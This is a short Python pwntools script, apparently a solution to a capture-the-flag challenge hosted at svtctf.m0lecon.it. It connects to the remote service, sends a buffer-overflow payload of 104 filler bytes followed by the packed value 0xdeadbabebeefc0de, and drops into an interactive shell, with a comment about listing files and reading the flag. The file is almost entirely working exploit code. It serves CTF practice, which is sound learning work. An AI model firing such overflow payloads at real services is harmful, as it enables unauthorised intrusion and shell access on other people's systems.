#run ls and then cat on the flag

from pwn import *

# Connection details
HOST = 'svtctf.m0lecon.it'
PORT = 13430

# Establish connection
io = remote(HOST, PORT)

# Interact with the service
print(io.recvuntil(b'> ', timeout=2).decode())

payload = 104*b"a" + p64(0xdeadbabebeefc0de) + b"\n"
io.sendline(payload)

# Interactive mode (optional - comment out if you want to script everything)
io.interactive()

# Or continue with your custom payload logic
# response = io.recvline()
# print(response)

io.close()